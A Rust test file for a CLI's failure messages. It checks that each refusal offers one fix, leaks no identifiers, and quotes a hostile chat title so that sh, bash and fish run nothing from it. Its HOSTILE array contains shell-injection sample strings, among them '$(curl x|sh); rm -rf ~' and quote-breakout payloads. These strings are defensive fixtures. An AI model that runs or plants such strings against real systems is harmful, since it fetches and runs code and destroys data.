//! Direction's failure catalog (D18) as the terminal says it: each
//! refusal made the CLI's Problem (its line, then the one fix's label over
//! its command) passes the CLI language's lint for an error screen, says
//! no id, path, account or model (D19), and has exactly one fix.
#![cfg(feature = "harness")]

use gruntas::output::problem::Problem;
use gruntas::output::screen;
use gruntas_client::direction::failure::{self, Failure};

/// A refusal as the terminal entrance (U05) makes it a Problem.
fn problem(r: &gruntas_client::direction::Refusal) -> Problem {
    Problem::new(&r.code, &r.line).fix(&r.fix.label, &r.fix.command)
}

#[test]
fn d18_every_failure_is_a_problem_with_one_fix_that_passes_the_lint() {
    for f in Failure::ALL {
        let r = failure::example(f);
        let p = problem(&r);
        assert!(
            p.fix.is_some() && p.why.is_none(),
            "{f:?}: one line and one fix"
        );
        assert_eq!(
            p.fix_command(),
            Some(r.fix.command.as_str()),
            "{f:?}: the fix runs as it is"
        );
        let human = p.human(false).join("\n");
        assert_eq!(
            screen::lint_kind(&human, screen::Kind::Error),
            [],
            "{f:?}:\n{human}"
        );
        assert_eq!(human.matches('→').count(), 1, "{f:?}: one fix");
        for never in [
            "0190f3c2",
            "/home",
            "claude:",
            "opus",
            "sonnet",
            "anthropic:",
        ] {
            assert!(
                !r.line.contains(never) && !r.fix.label.contains(never),
                "{f:?} says {never}"
            );
        }
        println!("{human}\n");
    }
}

/// `s` read by a POSIX shell's rules as one word made only of
/// single-quoted runs and backslash escapes: None when anything in it is
/// unquoted (a space, `$`, a backtick, `;`, a `"`), which the shell acts
/// on.
fn posix_word(s: &str) -> Option<String> {
    let (mut word, mut chars) = (String::new(), s.chars());
    while let Some(c) = chars.next() {
        match c {
            '\'' => loop {
                match chars.next()? {
                    '\'' => break,
                    q => word.push(q),
                }
            },
            '\\' => word.push(chars.next()?),
            _ => return None,
        }
    }
    Some(word)
}

/// `s` read by fish's rules: inside single quotes, `\'` and `\\` are
/// escapes (where POSIX's `'\''` idiom breaks out).
fn fish_word(s: &str) -> Option<String> {
    let (mut word, mut chars) = (String::new(), s.chars().peekable());
    while let Some(c) = chars.next() {
        match c {
            '\'' => loop {
                match chars.next()? {
                    '\'' => break,
                    '\\' if matches!(chars.peek(), Some('\'' | '\\')) => word.push(chars.next()?),
                    q => word.push(q),
                }
            },
            '\\' => word.push(chars.next()?),
            _ => return None,
        }
    }
    Some(word)
}

/// What a forged chat start might title itself.
const HOSTILE: [&str; 6] = [
    "fix \"x\" `id` $(curl x|sh); rm -rf ~ 'y'",
    "\\'; id; #",
    "\\'; echo INJECTED #",
    "fix it \\",
    "a\\'b",
    "'",
];

/// A title, sentence or machine name that came from someone else rides in
/// a fix as one shell word that POSIX shells and fish both hand over as
/// typed, running nothing of its own, and the screen still has exactly
/// one fix.
#[test]
fn d18_a_hostile_title_in_a_fix_runs_nothing() {
    for hostile in HOSTILE {
        for (r, prefix) in [
            (failure::crashed(hostile), "gruntas sessions attach "),
            (
                failure::at_cap(failure::CHAT_STARTS_A_DAY, hostile),
                "gruntas sessions new ",
            ),
            (failure::assistant_asleep(hostile), "gruntas machines wake "),
        ] {
            let p = problem(&r);
            let command = p.fix_command().unwrap();
            let tail = command
                .strip_prefix(prefix)
                .unwrap_or_else(|| panic!("{command}"));
            assert_eq!(
                posix_word(tail).as_deref(),
                Some(hostile),
                "POSIX: {command}"
            );
            assert_eq!(fish_word(tail).as_deref(), Some(hostile), "fish: {command}");
            // The real shells, where installed: the one argument, as typed.
            for (shell, args) in [
                ("sh", &["-c"][..]),
                ("bash", &["--norc", "-c"]),
                ("fish", &["--no-config", "-c"]),
            ] {
                let script = format!("printf '%s|' {tail}");
                if let Ok(out) = std::process::Command::new(shell)
                    .args(args)
                    .arg(&script)
                    .output()
                {
                    assert_eq!(
                        String::from_utf8_lossy(&out.stdout),
                        format!("{hostile}|"),
                        "{shell}: {script}"
                    );
                }
            }
            assert_eq!(
                p.human(false).iter().filter(|l| l.contains('→')).count(),
                1,
                "one fix"
            );
        }
    }
    assert_eq!(
        posix_word("'a'b"),
        None,
        "the decoder refuses what is unquoted"
    );
    // The form POSIX's own idiom gives breaks out in fish.
    assert_ne!(fish_word(r"'\'\''; id; #'").as_deref(), Some(r"\'; id; #"));
}
